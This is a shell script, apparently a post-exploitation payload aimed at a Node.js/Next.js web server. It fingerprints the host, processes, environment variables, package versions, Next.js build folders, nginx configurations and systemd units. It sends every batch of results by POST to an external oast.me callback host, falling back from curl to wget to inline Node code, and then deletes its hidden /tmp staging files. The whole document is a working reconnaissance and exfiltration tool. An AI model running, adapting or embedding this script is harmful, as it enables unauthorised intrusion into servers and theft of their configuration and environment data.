#!/bin/sh
export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
ODH="http://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me"
NBP=""
for p in /proc/[0-9]*/exe; do
  t=$(readlink "$p" 2>/dev/null)
  case "$t" in */node) NBP="$NBP $t";; esac
done
NBP="/proc/self/exe /usr/local/bin/node /usr/bin/node $NBP"

postf() {
  for c in /usr/bin/curl /usr/local/bin/curl curl; do
    command -v "$c" >/dev/null 2>&1 || continue
    "$c" -s -m 8 --data-binary @"$2" "$ODH/$1" >/dev/null 2>&1 && return 0
  done
  for w in /usr/bin/wget /usr/local/bin/wget wget; do
    command -v "$w" >/dev/null 2>&1 || continue
    "$w" -q -T 8 --post-file="$2" -O /dev/null "$ODH/$1" >/dev/null 2>&1 && return 0
  done
  for nb in $NBP; do
    [ -e "$nb" ] || continue
    "$nb" -e 'const fs=require("fs"),h=require("http");const d=fs.readFileSync(process.argv[1]);const u=new URL(process.argv[2]);const r=h.request({hostname:u.hostname,port:u.port||80,path:u.pathname,method:"POST",headers:{"Content-Type":"text/plain","Content-Length":d.length}},()=>process.exit(0));r.on("error",()=>process.exit(1));r.write(d);r.end();setTimeout(()=>process.exit(0),6000)' "$2" "$ODH/$1" >/dev/null 2>&1 && return 0
  done
}

T=$$
{
  echo "HELLO pid=$$ ppid=$PPID uid=$(id) host=$(hostname) pwd=$(pwd) date=$(date)"
  echo "PPID CMDLINE: $(tr '\000' ' ' < /proc/$PPID/cmdline 2>/dev/null)"
  echo "PPID EXE: $(readlink /proc/$PPID/exe 2>/dev/null) CWD: $(readlink /proc/$PPID/cwd 2>/dev/null)"
  echo "SELF ENV PWD=$(pwd)"
  env | grep -E '^(PWD|HOME|PATH|PORT|NODE_ENV|NEXT_|HOSTNAME)=' 
} > /tmp/.jrh.$T 2>&1
postf r1_hello /tmp/.jrh.$T

F1=/tmp/.jra.$T
(
  echo "=== NODE & SHARP & NEXT ==="
  echo "process.version self: $(readlink /proc/$PPID/exe) "
  for n in /proc/$PPID/exe $(readlink /proc/$PPID/exe 2>/dev/null) /usr/local/bin/node /usr/bin/node; do
    [ -x "$n" ] || continue
    echo "NODE BIN $n -> $("$n" -p 'process.version' 2>&1)"
  done
  for d in /proc/[0-9]*; do
    p=${d#/proc/}
    cmd=$(tr '\000' ' ' < "$d/cmdline" 2>/dev/null)
    case "$cmd" in
      *node*|*next*|*npm*|*pm2*)
        echo "PID $p exe=$(readlink $d/exe 2>/dev/null) cwd=$(readlink $d/cwd 2>/dev/null) :: $cmd"
        ;;
    esac
  done
  for cwd in $(readlink /proc/[0-9]*/cwd 2>/dev/null | sort -u) /app /var/www /var/www/* /opt/* /srv/* /home/*; do
    [ -d "$cwd" ] || continue
    if [ -f "$cwd/package.json" ]; then
      echo "--- PKG $cwd/package.json"
      grep -E '"(name|version|next|sharp)"' "$cwd/package.json" | head -10
    fi
    for nb in $(readlink /proc/$PPID/exe 2>/dev/null) /usr/local/bin/node; do
      if [ -x "$nb" ] && [ -d "$cwd/node_modules/sharp" ]; then
        (cd "$cwd" && "$nb" -e 'try{const s=require("sharp");console.log("SHARP_VER",s.versions,"conc",s.concurrency())}catch(e){console.log("SERR",String(e).slice(0,200))}' 2>&1 | head -4)
        break
      fi
    done
    ls -la "$cwd/.next" 2>/dev/null | head -30
    ls -la "$cwd/.next/server/app" 2>/dev/null | head -40
  done
) > "$F1" 2>&1
postf r2_ver "$F1"

F2=/tmp/.jrb.$T
(
  echo "=== WEB ROOTS & HOME.HTML SEARCH ==="
  find / -name 'home.html' -o -name 'build-manifest.json' -o -name 'prerender-manifest.json' 2>/dev/null | grep -v proc | head -30
  for h in $(find / -name 'home.html' 2>/dev/null | head -5); do
    echo "--- HOME HTML FILE: $h ($(stat -c %s "$h" 2>/dev/null) bytes)"
    ls -la "$(dirname "$h")" | head -20
    grep -o '禁止\|sifu\|司凤\|<body[^>]*>\|<main[^>]*>\|__NEXT_DATA__' "$h" 2>/dev/null | head -10
  done
  cat /etc/nginx/conf.d/* /etc/nginx/sites-enabled/* /etc/nginx/nginx.conf 2>/dev/null | grep -v '^\s*#' | head -150
  ls -la /etc/systemd/system/ 2>/dev/null | grep -iE 'jcr|next|radio|node|pm2'
  cat /etc/systemd/system/*jcr* /etc/systemd/system/*radio* /etc/systemd/system/*next* 2>/dev/null | head -80
) > "$F2" 2>&1
postf r3_webroot "$F2"
rm -f /tmp/.jrh.$T "$F1" "$F2"
